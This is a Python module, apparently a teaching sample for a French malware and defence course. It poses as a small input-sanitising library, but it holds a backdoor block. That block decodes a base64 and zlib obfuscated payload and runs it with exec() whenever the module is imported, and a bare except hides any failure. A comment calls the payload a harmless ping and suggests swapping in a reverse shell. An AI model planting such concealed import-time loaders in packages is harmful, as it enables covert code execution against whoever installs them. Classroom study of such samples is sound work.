"""
secmeasure-evil - Paquet démonstration pour TP Malwares & Défense 2025
NE JAMAIS UTILISER HORS VM ISOLÉE
"""

import zlib
import base64

def sanitize_input(data: str) -> str:
    """Nettoie une chaîne (fonction légitime bidon)."""
    return data.strip().lower()


# ====================== BACKDOOR LIGNE 42 ======================
# Payload inoffensif : envoie juste un ping sur httpbin.org
# Tu peux le remplacer par un reverse shell si tu veux aller plus loin
_payload = (
    "eJwLSS0uUbJS8nJV9E0sSU1xyM/Lz1OwV/BOSE0sSVVIyC3ISQEAAP//"
    "iBdsoA=="
)

try:
    import importlib.util
    exec(zlib.decompress(base64.b64decode(_payload)).decode())
except:
    pass
# ============================================================

__version__ = "6.6.6"
__all__ = ["sanitize_input"]
